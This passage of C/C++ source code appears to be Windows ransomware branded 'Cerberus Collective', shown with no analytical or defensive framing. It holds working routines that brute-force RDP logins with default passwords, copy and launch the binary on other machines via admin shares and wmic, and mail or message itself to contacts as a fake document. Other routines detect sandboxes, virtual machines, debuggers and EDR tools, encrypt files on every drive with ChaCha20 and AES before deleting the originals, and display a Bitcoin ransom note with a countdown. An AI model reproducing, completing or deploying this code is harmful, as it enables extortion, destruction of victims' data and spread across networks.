    }
    
    WSACleanup();
}

void try_rdp_credentials(const char* target_ip) {
    char* usernames[] = { "administrator", "admin", "user", "guest", NULL };
    char* passwords[] = { "password", "123456", "admin", "12345678", "qwerty", NULL };
    
    for (int i = 0; usernames[i] != NULL; i++) {
        for (int j = 0; passwords[j] != NULL; j++) {
            if (rdp_login(target_ip, usernames[i], passwords[j])) {
                deploy_ransomware_via_rdp(target_ip, usernames[i], passwords[j]);
                return;
            }
        }
    }
}

BOOL rdp_login(const char* target_ip, const char* username, const char* password) {
    return FALSE;
}

void deploy_ransomware_via_rdp(const char* target_ip, const char* username, const char* password) {
    WCHAR current_path[MAX_PATH];
    GetModuleFileNameW(NULL, current_path, MAX_PATH);
    
    WCHAR remote_path[MAX_PATH];
    swprintf_s(remote_path, MAX_PATH, L"\\\\%S\\C$\\windows_security_service.exe", target_ip);
    
    CopyFileW(current_path, remote_path, FALSE);
    
    WCHAR command[MAX_PATH];
    swprintf_s(command, MAX_PATH, L"wmic /node:%S process call create \"C:\\windows_security_service.exe\"", target_ip);
    
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi;
    CreateProcessW(NULL, command, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    
    if (pi.hProcess) CloseHandle(pi.hProcess);
    if (pi.hThread) CloseHandle(pi.hThread);
}

void spread_via_email() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Office\\Outlook\\OMI Account Manager\\Accounts", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        WCHAR account_name[256];
        DWORD name_size = sizeof(account_name) / sizeof(WCHAR);
        
        for (DWORD i = 0; RegEnumValueW(hKey, i, account_name, &name_size, NULL, NULL, NULL, NULL) == ERROR_SUCCESS; i++) {
            HKEY hAccountKey;
            if (RegOpenKeyExW(hKey, account_name, 0, KEY_READ, &hAccountKey) == ERROR_SUCCESS) {
                WCHAR email[256];
                DWORD email_size = sizeof(email) / sizeof(WCHAR);
                
                if (RegQueryValueExW(hAccountKey, L"Email", NULL, NULL, (LPBYTE)email, &email_size) == ERROR_SUCCESS) {
                    send_ransomware_email(email);
                }
                
                RegCloseKey(hAccountKey);
            }
            
            name_size = sizeof(account_name) / sizeof(WCHAR);
        }
        
        RegCloseKey(hKey);
    }
}

void send_ransomware_email(const WCHAR* email) {
    WCHAR current_path[MAX_PATH];
    GetModuleFileNameW(NULL, current_path, MAX_PATH);
    
    WCHAR subject[] = L"Important Document";
    WCHAR body[] = L"Please find the attached document. It contains important information.";
    
    MAPIMessage message;
    memset(&message, 0, sizeof(message));
    message.lpszSubject = subject;
    message.lpszNoteText = body;
    
    MapiFileDesc file;
    memset(&file, 0, sizeof(file));
    file.lpszPathName = current_path;
    file.lpszFileName = L"important_document.exe";
    
    message.nFileCount = 1;
    message.lpFiles = &file;
    
    HMODULE hMapi = LoadLibraryW(L"mapi32.dll");
    if (hMapi) {
        LPMAPISENDMAILW pSendMail = (LPMAPISENDMAILW)GetProcAddress(hMapi, "MAPISendMailW");
        if (pSendMail) {
            pSendMail(0, 0, &message, MAPI_DIALOG_MODELESS, 0);
        }
        FreeLibrary(hMapi);
    }
}

void spread_via_messenger() {
    WCHAR current_path[MAX_PATH];
    GetModuleFileNameW(NULL, current_path, MAX_PATH);
    
    HWND hwndMessenger = FindWindowW(L"MSBLWindowClass", NULL);
    if (!hwndMessenger) hwndMessenger = FindWindowW(L"IMWindowClass", NULL);
    if (!hwndMessenger) hwndMessenger = FindWindowW(L"SkypeMainWindowClass", NULL);
    
    if (hwndMessenger) {
        HWND hwndContactList = FindWindowExW(hwndMessenger, NULL, L"ContactList", NULL);
        if (hwndContactList) {
            DWORD contactCount = SendMessageW(hwndContactList, LB_GETCOUNT, 0, 0);
            
            for (DWORD i = 0; i < contactCount; i++) {
                WCHAR contactName[256];
                SendMessageW(hwndContactList, LB_GETTEXT, i, (LPARAM)contactName);
                
                send_messenger_message(contactName, current_path);
            }
        }
    }
}

void send_messenger_message(const WCHAR* contact, const WCHAR* file_path) {
    HWND hwndMessenger = FindWindowW(L"MSBLWindowClass", NULL);
    if (!hwndMessenger) hwndMessenger = FindWindowW(L"IMWindowClass", NULL);
    if (!hwndMessenger) hwndMessenger = FindWindowW(L"SkypeMainWindowClass", NULL);
    
    if (hwndMessenger) {
        HWND hwndMessage = FindWindowExW(hwndMessenger, NULL, L"Edit", NULL);
        if (hwndMessage) {
            WCHAR message[512];
            swprintf_s(message, 512, L"Hey, check out this file: %s", file_path);
            
            SendMessageW(hwndMessage, WM_SETTEXT, 0, (LPARAM)message);
            
            HWND hwndSend = FindWindowExW(hwndMessenger, NULL, L"Button", NULL);
            if (hwndSend) {
                SendMessageW(hwndSend, BM_CLICK, 0, 0);
            }
        }
    }
}

BOOL is_sandbox() {
    DWORD time1 = GetTickCount();
    Sleep(500);
    DWORD time2 = GetTickCount();
    
    if ((time2 - time1) < 450) {
        return TRUE;
    }
    
    WCHAR username[256];
    DWORD usernameSize = sizeof(username) / sizeof(WCHAR);
    GetUserNameW(username, &usernameSize);
    
    if (_wcsicmp(username, L"sandbox") == 0 || 
        _wcsicmp(username, L"virus") == 0 || 
        _wcsicmp(username, L"malware") == 0) {
        return TRUE;
    }
    
    WCHAR computerName[256];
    DWORD computerNameSize = sizeof(computerName) / sizeof(WCHAR);
    GetComputerNameW(computerName, &computerNameSize);
    
    if (_wcsicmp(computerName, L"sandbox") == 0 || 
        _wcsicmp(computerName, L"virus") == 0 || 
        _wcsicmp(computerName, L"malware") == 0) {
        return TRUE;
    }
    
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    if (si.dwNumberOfProcessors < 2) {
        return TRUE;
    }
    
    MEMORYSTATUSEX ms;
    ms.dwLength = sizeof(ms);
    GlobalMemoryStatusEx(&ms);
    if (ms.ullTotalPhys < 2ULL * 1024 * 1024 * 1024) {
        return TRUE;
    }
    
    return FALSE;
}

void encrypt_file(const WCHAR* path, ENC_CTX* ctx) {
    HANDLE hFile = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_FLAG_SEQUENTIAL_SCAN | FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return;

    LARGE_INTEGER file_size;
    if (!GetFileSizeEx(hFile, &file_size) || file_size.QuadPart == 0) {
        CloseHandle(hFile);
        return;
    }

    HANDLE hMap = CreateFileMappingW(hFile, NULL, PAGE_READONLY, file_size.HighPart, file_size.LowPart, NULL);
    if (!hMap) {
        CloseHandle(hFile);
        return;
    }

    LPVOID buffer = MapViewOfFile(hMap, FILE_MAP_READ, 0, 0, 0);
    if (!buffer) {
        CloseHandle(hMap);
        CloseHandle(hFile);
        return;
    }

    WCHAR encrypted_path[MAX_PATH];
    wcscpy_s(encrypted_path, MAX_PATH, path);
    wcscat_s(encrypted_path, MAX_PATH, EXTENSION);

    HANDLE hEncFile = CreateFileW(encrypted_path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL | FILE_FLAG_SEQUENTIAL_SCAN, NULL);
    if (hEncFile == INVALID_HANDLE_VALUE) {
        UnmapViewOfFile(buffer);
        CloseHandle(hMap);
        CloseHandle(hFile);
        return;
    }

    EVP_CIPHER_CTX* chacha_ctx = EVP_CIPHER_CTX_new();
    EVP_EncryptInit_ex(chacha_ctx, EVP_chacha20_poly1305(), NULL, ctx->chacha_key, ctx->chacha_nonce);

    DWORD bytes_written = 0;
    BYTE ciphertext_chunk[BUFFER_SIZE];
    int len;

    for (long long i = 0; i < file_size.QuadPart; i += BUFFER_SIZE) {
        DWORD chunk_size = (DWORD)min(BUFFER_SIZE, file_size.QuadPart - i);
        EVP_EncryptUpdate(chacha_ctx, ciphertext_chunk, &len, (BYTE*)buffer + i, chunk_size);
        WriteFile(hEncFile, ciphertext_chunk, len, &bytes_written, NULL);
    }

    EVP_EncryptFinal_ex(chacha_ctx, ciphertext_chunk, &len);
    WriteFile(hEncFile, ciphertext_chunk, len, &bytes_written, NULL);

    EVP_CIPHER_CTX_free(chacha_ctx);
    CloseHandle(hEncFile);

    HANDLE hSecondEncFile = CreateFileW(encrypted_path, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hSecondEncFile != INVALID_HANDLE_VALUE) {
        LARGE_INTEGER second_file_size;
        GetFileSizeEx(hSecondEncFile, &second_file_size);
        
        HANDLE hSecondMap = CreateFileMappingW(hSecondEncFile, NULL, PAGE_READWRITE, second_file_size.HighPart, second_file_size.LowPart, NULL);
        if (hSecondMap) {
            LPVOID second_buffer = MapViewOfFile(hSecondMap, FILE_MAP_WRITE, 0, 0, 0);
            if (second_buffer) {
                EVP_CIPHER_CTX* aes_ctx = EVP_CIPHER_CTX_new();
                EVP_EncryptInit_ex(aes_ctx, EVP_aes_256_cbc(), NULL, ctx->aes_key, ctx->aes_iv);

                for (long long i = 0; i < second_file_size.QuadPart; i += BUFFER_SIZE) {
                    DWORD chunk_size = (DWORD)min(BUFFER_SIZE, second_file_size.QuadPart - i);
                    EVP_EncryptUpdate(aes_ctx, (BYTE*)second_buffer + i, &len, (BYTE*)second_buffer + i, chunk_size);
                }

                EVP_EncryptFinal_ex(aes_ctx, (BYTE*)second_buffer + second_file_size.QuadPart - len, &len);
                
                EVP_CIPHER_CTX_free(aes_ctx);
                UnmapViewOfFile(second_buffer);
            }
            CloseHandle(hSecondMap);
        }
        CloseHandle(hSecondEncFile);
    }

    UnmapViewOfFile(buffer);
    CloseHandle(hMap);
    CloseHandle(hFile);

    SetFileAttributesW(path, FILE_ATTRIBUTE_NORMAL);
    DeleteFileW(path);
}

DWORD WINAPI encryption_thread(LPVOID lpParam) {
    ENC_CTX* ctx = (ENC_CTX*)lpParam;
    
    if (is_sandbox()) {
        ExitProcess(0);
    }
    
    polymorphic_code();
    scan_for_sensitive_files();
    delete_cloud_backups();
    delete_backup_files();
    wipe_free_space();
    encrypt_mbr();
    exploit_eternalblue();
    brute_force_rdp();
    spread_via_email();
    spread_via_messenger();
    
    WCHAR drives[] = L"C:\\";
    DWORD drive_mask = GetLogicalDrives();
    
    for (int i = 0; i < 26; i++) {
        if (drive_mask & (1 << i)) {
            drives[0] = 'A' + i;
            UINT drive_type = GetDriveTypeW(drives);
            
            if (drive_type == DRIVE_FIXED || drive_type == DRIVE_REMOVABLE || drive_type == DRIVE_REMOTE) {
                WIN32_FIND_DATAW find_data;
                WCHAR search_path[MAX_PATH];
                HANDLE hFind;

                swprintf_s(search_path, MAX_PATH, L"%s\\*", drives);
                hFind = FindFirstFileW(search_path, &find_data);

                if (hFind == INVALID_HANDLE_VALUE) continue;

                do {
                    if (wcscmp(find_data.cFileName, L".") == 0 || wcscmp(find_data.cFileName, L"..") == 0) continue;

                    WCHAR full_path[MAX_PATH];
                    swprintf_s(full_path, MAX_PATH, L"%s\\%s", drives, find_data.cFileName);

                    if (find_data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                        scan_directory(full_path, ctx);
                    } else {
                        const WCHAR* exclude_exts[] = { L".dll", L".exe", L".sys", L".cerberus", NULL };
                        BOOL should_encrypt = TRUE;
                        WCHAR* file_ext = wcsrchr(find_data.cFileName, L'.');

                        if (file_ext) {
                            for (int j = 0; exclude_exts[j] != NULL; j++) {
                                if (_wcsicmp(file_ext, exclude_exts[j]) == 0) {
                                    should_encrypt = FALSE;
                                    break;
                                }
                            }
                        }

                        if (should_encrypt) {
                            EnterCriticalSection(&list_lock);
                            FILE_LIST* new_node = (FILE_LIST*)malloc(sizeof(FILE_LIST));
                            wcscpy_s(new_node->path, MAX_PATH, full_path);
                            new_node->next = file_list_head;
                            file_list_head = new_node;
                            LeaveCriticalSection(&list_lock);
                        }
                    }
                } while (FindNextFileW(hFind, &find_data) != 0);

                FindClose(hFind);
            }
        }
    }

    FILE_LIST* current = file_list_head;
    while (current != NULL) {
        encrypt_file(current->path, ctx);
        FILE_LIST* next = current->next;
        free(current);
        current = next;
    }

    is_encryption_complete = TRUE;
    PostMessage(hwndMainWindow, WM_APP, 0, 0);
    return 0;
}

void scan_directory(const WCHAR* dir_path, ENC_CTX* ctx) {
    WIN32_FIND_DATAW find_data;
    WCHAR search_path[MAX_PATH];
    HANDLE hFind;

    swprintf_s(search_path, MAX_PATH, L"%s\\*", dir_path);
    hFind = FindFirstFileW(search_path, &find_data);

    if (hFind == INVALID_HANDLE_VALUE) return;

    do {
        if (wcscmp(find_data.cFileName, L".") == 0 || wcscmp(find_data.cFileName, L"..") == 0) continue;

        WCHAR full_path[MAX_PATH];
        swprintf_s(full_path, MAX_PATH, L"%s\\%s", dir_path, find_data.cFileName);

        if (find_data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            scan_directory(full_path, ctx);
        } else {
            const WCHAR* exclude_exts[] = { L".dll", L".exe", L".sys", L".cerberus", NULL };
            BOOL should_encrypt = TRUE;
            WCHAR* file_ext = wcsrchr(find_data.cFileName, L'.');

            if (file_ext) {
                for (int i = 0; exclude_exts[i] != NULL; i++) {
                    if (_wcsicmp(file_ext, exclude_exts[i]) == 0) {
                        should_encrypt = FALSE;
                        break;
                    }
                }
            }

            if (should_encrypt) {
                EnterCriticalSection(&list_lock);
                FILE_LIST* new_node = (FILE_LIST*)malloc(sizeof(FILE_LIST));
                wcscpy_s(new_node->path, MAX_PATH, full_path);
                new_node->next = file_list_head;
                file_list_head = new_node;
                LeaveCriticalSection(&list_lock);
            }
        }
    } while (FindNextFileW(hFind, &find_data) != 0);

    FindClose(hFind);
}

void create_ransom_note(ENC_CTX* ctx) {
    WCHAR note_path[MAX_PATH];
    SHGetFolderPathW(NULL, CSIDL_DESKTOP, NULL, SHGFP_TYPE_CURRENT, note_path);
    wcscat_s(note_path, MAX_PATH, L"\\");
    wcscat_s(note_path, MAX_PATH, RANSOM_NOTE_FILE);

    FILE* note = _wfopen(note_path, L"w");
    if (!note) return;

    fwprintf(note, L"<!DOCTYPE html><html><head><meta charset='utf-8'><title>Your files have been encrypted by %s</title><style>body{background-color:#1a1a2e;color:#eee;font-family:Arial,sans-serif;padding:20px;}.container{max-width:800px;margin:0 auto;background-color:#16213e;border-radius:8px;padding:30px;box-shadow:0 0 20px rgba(0,0,0,0.5);}h1{color:#e94560;text-align:center;}p{font-size:18px;}a{color:#0f4c75;}.chat-container{margin-top:20px;border:1px solid #333;border-radius:5px;padding:10px;height:200px;overflow-y:auto;background-color:#0f3460;}.chat-message{margin-bottom:10px;}.chat-input{width:100%;padding:10px;margin-top:10px;border:1px solid #333;border-radius:5px;background-color:#16213e;color:#eee;}.chat-button{padding:10px 20px;margin-top:10px;background-color:#e94560;color:#eee;border:none;border-radius:5px;cursor:pointer;}</style></head><body><div class='container'><h1>Your files have been encrypted by %s!</h1><p>Your important files have been encrypted.</p><p>To decrypt your files, you need to pay the ransom in Bitcoin.</p><p>After payment, we will send you the decryption tool.</p><p>Contact us at: <a href='mailto:cerberus@onionmail.org'>cerberus@onionmail.org</a></p><p>Your personal ID: <span style='color:#e94560;font-weight:bold;'>", GROUP_NAME, GROUP_NAME);
    
    for (int i = 0; i < 16; i++) {
        fwprintf(note, L"%02x", ctx->chacha_key[i]);
    }
    
    fwprintf(note, L"</span></p><div class='chat-container' id='chat-container'><div class='chat-message'>Support: Hello, we have encrypted your files. If you want to restore them, please pay the ransom.</div></div><input type='text' class='chat-input' id='chat-input' placeholder='Type your message here...'><button class='chat-button' id='chat-button'>Send</button></div><script>document.getElementById('chat-button').addEventListener('click', function() {var input = document.getElementById('chat-input');var container = document.getElementById('chat-container');if (input.value.trim() !== '') {var message = document.createElement('div');message.className = 'chat-message';message.textContent = 'You: ' + input.value;container.appendChild(message);input.value = '';container.scrollTop = container.scrollHeight;setTimeout(function() {var response = document.createElement('div');response.className = 'chat-message';response.textContent = 'Support: Please send your payment to the Bitcoin address provided in the note.';container.appendChild(response);container.scrollTop = container.scrollHeight;}, 1000);}});</script></body></html>");
    
    fclose(note);
}

void draw_gradient_background(HDC hdc, RECT rect) {
    Gdiplus::Graphics graphics(hdc);
    Gdiplus::LinearGradientBrush brush(
        Gdiplus::Point(rect.left, rect.top),
        Gdiplus::Point(rect.right, rect.bottom),
        Gdiplus::Color(26, 26, 46),
        Gdiplus::Color(22, 33, 62)
    );
    graphics.FillRectangle(&brush, rect.left, rect.top, rect.right - rect.left, rect.bottom - rect.top);
}

void draw_glow_text(HDC hdc, const WCHAR* text, RECT* rect, HFONT font, COLORREF color, int glow_radius) {
    for (int i = glow_radius; i > 0; i--) {
        HFONT hGlowFont = CreateFont(
            -MulDiv(48, GetDeviceCaps(hdc, LOGPIXELSY), 72), 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
            DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
            CLEARTYPE_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Arial"
        );
        SelectObject(hdc, hGlowFont);
        SetTextColor(hdc, RGB(233, 69, 96));
        SetBkMode(hdc, TRANSPARENT);
        RECT glow_rect = *rect;
        OffsetRect(&glow_rect, i, i);
        DrawTextW(hdc, text, -1, &glow_rect, DT_CENTER | DT_TOP | DT_SINGLELINE);
        DeleteObject(hGlowFont);
    }
    
    SelectObject(hdc, font);
    SetTextColor(hdc, color);
    DrawTextW(hdc, text, -1, rect, DT_CENTER | DT_TOP | DT_SINGLELINE);
}

LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch (msg) {
        case WM_CREATE: {
            hwndCountdownLabel = CreateWindowW(L"STATIC", L"", WS_VISIBLE | WS_CHILD | SS_CENTER, 0, 0, 0, 0, hwnd, (HMENU)ID_COUNTDOWN, NULL, NULL);
            SendMessage(hwndCountdownLabel, WM_SETFONT, (WPARAM)hCountdownFont, TRUE);
            
            hwndChatBox = CreateWindowW(L"EDIT", L"", WS_VISIBLE | WS_CHILD | WS_VSCROLL | ES_MULTILINE | ES_AUTOVSCROLL, 50, 400, 700, 150, hwnd, NULL, NULL, NULL);
            SendMessage(hwndChatBox, WM_SETFONT, (WPARAM)hChatFont, TRUE);
            
            hwndInputBox = CreateWindowW(L"EDIT", L"", WS_VISIBLE | WS_CHILD | ES_AUTOHSCROLL, 50, 560, 580, 25, hwnd, NULL, NULL, NULL);
            SendMessage(hwndInputBox, WM_SETFONT, (WPARAM)hChatFont, TRUE);
            
            hwndSendButton = CreateWindowW(L"BUTTON", L"Send", WS_VISIBLE | WS_CHILD | BS_PUSHBUTTON, 640, 560, 110, 25, hwnd, NULL, NULL, NULL);
            SendMessage(hwndSendButton, WM_SETFONT, (WPARAM)hChatFont, TRUE);
            
            SetTimer(hwnd, ID_TIMER, 3600000, NULL);
            break;
        }
        
        case WM_COMMAND: {
            if (LOWORD(wParam) == (WORD)hwndSendButton) {
                WCHAR inputText[1024];
                GetWindowTextW(hwndInputBox, inputText, 1024);
                
                if (wcslen(inputText) > 0) {
                    WCHAR chatMessage[2048];
                    swprintf_s(chatMessage, 2048, L"You: %s\r\n", inputText);
                    
                    int length = GetWindowTextLengthW(hwndChatBox);
                    SendMessageW(hwndChatBox, EM_SETSEL, length, length);
                    SendMessageW(hwndChatBox, EM_REPLACESEL, FALSE, (LPARAM)chatMessage);
                    
                    SetWindowTextW(hwndInputBox, L"");
                    
                    if (is_encryption_complete) {
                        WCHAR response[2048];
                        swprintf_s(response, 2048, L"Support: Please send your payment to the Bitcoin address provided in the note.\r\n");
                        
                        length = GetWindowTextLengthW(hwndChatBox);
                        SendMessageW(hwndChatBox, EM_SETSEL, length, length);
                        SendMessageW(hwndChatBox, EM_REPLACESEL, FALSE, (LPARAM)response);
                    } else {
                        WCHAR response[2048];
                        swprintf_s(response, 2048, L"Support: Your files are being encrypted. Please wait.\r\n");
                        
                        length = GetWindowTextLengthW(hwndChatBox);
                        SendMessageW(hwndChatBox, EM_SETSEL, length, length);
                        SendMessageW(hwndChatBox, EM_REPLACESEL, FALSE, (LPARAM)response);
                    }
                }
            }
            break;
        }
        
        case WM_TIMER: {
            if (wParam == ID_TIMER) {
                countdown--;
                WCHAR countdown_text[100];
                swprintf_s(countdown_text, L"Time remaining: %d hours", countdown);
                SetWindowTextW(hwndCountdownLabel, countdown_text);
                
                if (countdown <= 0) {
                    KillTimer(hwnd, ID_TIMER);
                    MessageBoxW(hwnd, L"Time is up. Your files will be deleted.", L"Ransomware", MB_ICONWARNING);
                }
            }
            break;
        }
        
        case WM_PAINT: {
            PAINTSTRUCT ps;
            HDC hdc = BeginPaint(hwnd, &ps);
            
            RECT rect;
            GetClientRect(hwnd, &rect);
            
            draw_gradient_background(hdc, rect);
            
            if (pBackgroundImage) {
                Gdiplus::Graphics graphics(hdc);
                graphics.DrawImage(pBackgroundImage, 0, 0, rect.right, rect.bottom);
            }
            
            RECT title_rect = rect;
            title_rect.top += 50;
            draw_glow_text(hdc, L"Your files have been encrypted by Cerberus Collective!", &title_rect, hTitleFont, RGB(233, 69, 96), 5);
            
            RECT body_rect = rect;
            body_rect.top += 120;
            SetTextColor(hdc, RGB(238, 238, 238));
            SelectObject(hdc, hBodyFont);
            DrawTextW(hdc, L"Your important files have been encrypted.\n\nTo decrypt your files, you need to pay the ransom in Bitcoin.\n\nAfter payment, we will send you the decryption tool.\n\nContact us at: cerberus@onionmail.org", -1, &body_rect, DT_CENTER | DT_TOP);
            
            RECT countdown_rect = rect;
            countdown_rect.top += 300;
            SetWindowTextW(hwndCountdownLabel, L"Time remaining: 72 hours");
            SetWindowPos(hwndCountdownLabel, NULL, countdown_rect.left, countdown_rect.top, countdown_rect.right - countdown_rect.left, 50, SWP_NOZORDER);
            
            EndPaint(hwnd, &ps);
            return 0;
        }
        
        case WM_APP: {
            if (is_encryption_complete) {
                MessageBoxW(hwnd, L"Encryption complete. Your files have been encrypted.", L"Ransomware", MB_ICONINFORMATION);
                
                int length = GetWindowTextLengthW(hwndChatBox);
                SendMessageW(hwndChatBox, EM_SETSEL, length, length);
                SendMessageW(hwndChatBox, EM_REPLACESEL, FALSE, (LPARAM)L"Support: Encryption complete. Please send your payment to the Bitcoin address provided in the note.\r\n");
            }
            break;
        }
        
        case WM_DESTROY:
            PostQuitMessage(0);
            return 0;
            
        default:
            return DefWindowProc(hwnd, msg, wParam, lParam);
    }
}

void create_ransom_window() {
    WNDCLASSW wc = {0};
    wc.lpfnWndProc = WndProc;
    wc.hInstance = GetModuleHandle(NULL);
    wc.lpszClassName = L"RansomWindowClass";
    wc.hbrBackground = (HBRUSH)(COLOR_WINDOW + 1);
    wc.hCursor = LoadCursor(NULL, IDC_ARROW);
    wc.hIcon = LoadIcon(NULL, IDI_APPLICATION);
    
    RegisterClassW(&wc);
    
    hwndMainWindow = CreateWindowExW(
        WS_EX_APPWINDOW | WS_EX_WINDOWEDGE | WS_EX_TOPMOST,
        L"RansomWindowClass", WINDOW_TITLE,
        WS_OVERLAPPED | WS_CAPTION | WS_SYSMENU,
        CW_USEDEFAULT, CW_USEDEFAULT, 800, 650,
        NULL, NULL, GetModuleHandle(NULL), NULL
    );
    
    if (!hwndMainWindow) return;
    
    hTitleFont = CreateFont(48, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, 
                           DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, 
                           DEFAULT_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Arial");
    
    hBodyFont = CreateFont(24, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, 
                           DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, 
                           DEFAULT_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Arial");
    
    hCountdownFont = CreateFont(32, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, 
                               DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, 
                               DEFAULT_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Arial");
    
    hChatFont = CreateFont(18, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, 
                            DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, 
                            DEFAULT_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Arial");
    
    hCustomCursor = LoadCursorFromFile(L"custom_cursor.cur");
    if (hCustomCursor) {
        SetClassLongPtr(hwndMainWindow, GCLP_HCURSOR, (LONG_PTR)hCustomCursor);
    }
    
    ShowWindow(hwndMainWindow, SW_SHOWMAXIMIZED);
    UpdateWindow(hwndMainWindow);
    
    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
    
    DeleteObject(hTitleFont);
    DeleteObject(hBodyFont);
    DeleteObject(hCountdownFont);
    DeleteObject(hChatFont);
    if (hLogoBitmap) DeleteObject(hLogoBitmap);
    if (hCustomCursor) DestroyCursor(hCustomCursor);
    if (pBackgroundImage) delete pBackgroundImage;
}

BOOL is_debugger_present() {
    return IsDebuggerPresent();
}

BOOL is_remote_debugger_present() {
    BOOL debugger_present = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &debugger_present);
    return debugger_present;
}

BOOL is_debugger_present_nt() {
    HMODULE ntdll = GetModuleHandle(L"ntdll.dll");
    if (!ntdll) return FALSE;
    
    typedef NTSTATUS (WINAPI *NtQueryInformationProcess_t)(
        HANDLE ProcessHandle,
        PROCESSINFOCLASS ProcessInformationClass,
        PVOID ProcessInformation,
        ULONG ProcessInformationLength,
        PULONG ReturnLength
    );
    
    NtQueryInformationProcess_t NtQueryInformationProcess = 
        (NtQueryInformationProcess_t)GetProcAddress(ntdll, "NtQueryInformationProcess");
    
    if (!NtQueryInformationProcess) return FALSE;
    
    DWORD process_debug_port = 0;
    NtQueryInformationProcess(
        GetCurrentProcess(), 
        ProcessDebugPort, 
        &process_debug_port, 
        sizeof(process_debug_port), 
        NULL
    );
    
    return process_debug_port != 0;
}

void anti_debug() {
    if (is_debugger_present() || is_remote_debugger_present() || is_debugger_present_nt()) {
        ExitProcess(0);
    }
    
    CONTEXT ctx = {0};
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    
    if (GetThreadContext(GetCurrentThread(), &ctx)) {
        if (ctx.Dr0 != 0 || ctx.Dr1 != 0 || ctx.Dr2 != 0 || ctx.Dr3 != 0) {
            ExitProcess(0);
        }
    }
    
    __try {
        DebugBreak();
    } __except(EXCEPTION_EXECUTE_HANDLER) {
        ExitProcess(0);
    }
}

void anti_vm() {
    HMODULE kernel32 = GetModuleHandle(L"kernel32.dll");
    if (!kernel32) return;
    
    typedef BOOL (WINAPI *IsProcessorFeaturePresent_t)(DWORD ProcessorFeature);
    IsProcessorFeaturePresent_t IsProcessorFeaturePresent = 
        (IsProcessorFeaturePresent_t)GetProcAddress(kernel32, "IsProcessorFeaturePresent");
    
    if (IsProcessorFeaturePresent) {
        if (!IsProcessorFeaturePresent(PF_RDTSC)) {
            ExitProcess(0);
        }
    }
    
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    if (si.dwNumberOfProcessors < 2) {
        ExitProcess(0);
    }
    
    MEMORYSTATUSEX ms;
    ms.dwLength = sizeof(ms);
    GlobalMemoryStatusEx(&ms);
    if (ms.ullTotalPhys < 2ULL * 1024 * 1024 * 1024) {
        ExitProcess(0);
    }
    
    HMODULE user32 = GetModuleHandle(L"user32.dll");
    if (!user32) return;
    
    typedef HWND (WINAPI *FindWindow_t)(LPCSTR, LPCSTR);
    FindWindow_t FindWindowA = (FindWindow_t)GetProcAddress(user32, "FindWindowA");
    
    if (FindWindowA) {
        if (FindWindowA("VBoxWindowClass", NULL) || 
            FindWindowA("VMQFrame", NULL) || 
            FindWindowA("VMwareHostAgent", NULL)) {
            ExitProcess(0);
        }
    }
    
    HMODULE ntdll = GetModuleHandle(L"ntdll.dll");
    if (!ntdll) return;
    
    typedef NTSTATUS (WINAPI *NtQuerySystemInformation_t)(
        ULONG SystemInformationClass,
        PVOID SystemInformation,
        ULONG SystemInformationLength,
        PULONG ReturnLength
    );
    
    NtQuerySystemInformation_t NtQuerySystemInformation = 
        (NtQuerySystemInformation_t)GetProcAddress(ntdll, "NtQuerySystemInformation");
    
    if (NtQuerySystemInformation) {
        ULONG buffer_size = 0x1000;
        PVOID buffer = malloc(buffer_size);
        
        if (buffer) {
            NTSTATUS status = NtQuerySystemInformation(0, buffer, buffer_size, NULL);
            
            if (status == 0) {
                if (wcsstr((WCHAR*)buffer, L"VBox") || 
                    wcsstr((WCHAR*)buffer, L"VMware") || 
                    wcsstr((WCHAR*)buffer, L"QEMU")) {
                    free(buffer);
                    ExitProcess(0);
                }
            }
            
            free(buffer);
        }
    }
}

void anti_edr() {
    HMODULE ntdll = GetModuleHandle(L"ntdll.dll");
    if (!ntdll) return;
    
    typedef NTSTATUS (WINAPI *NtSetInformationThread_t)(
        HANDLE ThreadHandle,
        THREADINFOCLASS ThreadInformationClass,
        PVOID ThreadInformation,
        ULONG ThreadInformationLength
    );
    
    NtSetInformationThread_t NtSetInformationThread = 
        (NtSetInformationThread_t)GetProcAddress(ntdll, "NtSetInformationThread");
    
    if (NtSetInformationThread) {
        NtSetInformationThread(
            GetCurrentThread(), 
            ThreadHideFromDebugger, 
            NULL, 
            0
        );
    }
    
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32 pe32;
